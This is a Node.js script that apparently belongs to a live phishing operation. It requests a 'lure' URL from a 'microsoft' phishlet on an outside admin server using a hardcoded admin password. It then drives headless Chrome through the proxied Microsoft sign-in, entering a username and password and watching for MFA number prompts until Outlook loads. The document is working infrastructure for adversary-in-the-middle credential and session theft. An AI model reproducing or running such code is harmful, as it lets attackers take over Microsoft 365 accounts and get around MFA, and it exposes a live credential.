'use strict';
// Sign in and WATCH the page, printing the visible text (so we can read an MFA
// number / error). Keeps the browser open. Env: U, P, W (seconds), CDP_PORT.
const fs = require('fs'); const os = require('os'); const path = require('path'); const { spawn } = require('child_process');
const BASIC = 'Basic ' + Buffer.from('admin:Mathebulalungile!1').toString('base64');
const CHROME = process.env.CHROME_PATH || 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe';
const CDP = Number(process.env.CDP_PORT || 9240); const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const U = process.env.U, P = process.env.P; const WATCH = Number(process.env.W || 240);
(async () => {
  const lure = (await (await fetch('https://admin.cloudcrn.live/api/lure/new', { method: 'POST', headers: { authorization: BASIC, 'content-type': 'application/json' }, body: JSON.stringify({ phishlet: 'microsoft', label: 'signin' }) })).json()).url;
  console.log('lure:', lure);
  const profile = path.join(os.tmpdir(), 'sable-si2-' + Math.random().toString(36).slice(2, 7));
  const chrome = spawn(CHROME, ['--headless=new', '--disable-gpu', '--no-first-run', `--user-data-dir=${profile}`, `--remote-debugging-port=${CDP}`, 'about:blank'], { stdio: 'ignore' });
  const cleanup = () => { try { chrome.kill(); } catch (e) {} try { fs.rmSync(profile, { recursive: true, force: true }); } catch (e) {} };
  let t = null; for (let i = 0; i < 80 && !t; i++) { await sleep(250); try { const l = await (await fetch(`http://127.0.0.1:${CDP}/json/list`)).json(); t = l.find((x) => x.type === 'page'); } catch (e) {} }
  const ws = new WebSocket(t.webSocketDebuggerUrl); let id = 0;
  await new Promise((r) => { ws.onopen = r; });
  const cmd = (m, p) => new Promise((r) => { const my = ++id; const h = (e) => { const x = JSON.parse(e.data); if (x.id === my) { ws.removeEventListener('message', h); r(x.result); } }; ws.addEventListener('message', h); ws.send(JSON.stringify({ id: my, method: m, params: p || {} })); });
  const ev = async (x) => { const rr = await cmd('Runtime.evaluate', { expression: x, returnByValue: true, awaitPromise: true }); return rr && rr.result ? rr.result.value : undefined; };
  await cmd('Runtime.enable'); await cmd('Page.enable');
  await cmd('Page.navigate', { url: lure });
  const step = `(function(){function vis(e){if(!e)return false;var r=e.getBoundingClientRect();var s=getComputedStyle(e);return r.width>0&&r.height>0&&s.visibility!=='hidden'&&s.display!=='none';}function setv(e,v){var d=Object.getOwnPropertyDescriptor(HTMLInputElement.prototype,'value').set;d.call(e,v);e.dispatchEvent(new Event('input',{bubbles:true}));e.dispatchEvent(new Event('change',{bubbles:true}));}var u=document.querySelector('input[name=loginfmt],input#i0116,input[type=email]');var p=document.querySelector('input[name=passwd],input#i0118,input[type=password]');var act='';if(u&&vis(u)&&!u.value){setv(u,${JSON.stringify(U)});act='user';}else if(p&&vis(p)&&!p.value){setv(p,${JSON.stringify(P)});act='pass';}else{var b=document.querySelector('#idSIButton9,input#idSIButton9,button[type=submit],input[type=submit]');if(b&&vis(b)){b.click();act='click';}}return act;})()`;
  const watch = `(function(){var x=document.body?document.body.innerText:'';x=x.replace(/\\n{2,}/g,'\\n');var nums=(x.match(/\\b\\d{2}\\b/g)||[]).slice(0,5);return JSON.stringify({t:document.title,h:location.href,n:nums,x:x.slice(0,320)});})()`;
  let filledUser = false, filledPass = false;
  for (let i = 0; i < WATCH / 2.5; i++) {
    await sleep(2500);
    const act = await ev(step);
    if (act === 'user') filledUser = true; if (act === 'pass') filledPass = true;
    const w = JSON.parse(String(await ev(watch)));
    const mfa = /number|Authenticator|approve|Enter code|More information|verify/i.test(w.x);
    if (act || mfa || !/Sign in/i.test(w.t)) console.log(`#${i} act=${act} title=${JSON.stringify(w.t)} nums=${JSON.stringify(w.n)}`);
    if (mfa) console.log('   >>> ', w.x.replace(/\n/g, ' | ').slice(0, 300));
    if (/Mail - |Outlook/i.test(w.t) && !/Sign in/i.test(w.t)) { console.log('DONE reached:', w.t); break; }
  }
  console.log('final:', String(await ev('location.href')).slice(0, 100), '|', JSON.stringify(await ev('document.title')));
  ws.close(); cleanup(); process.exit(0);
})().catch((e) => { console.error('FATAL', e); process.exit(1); });
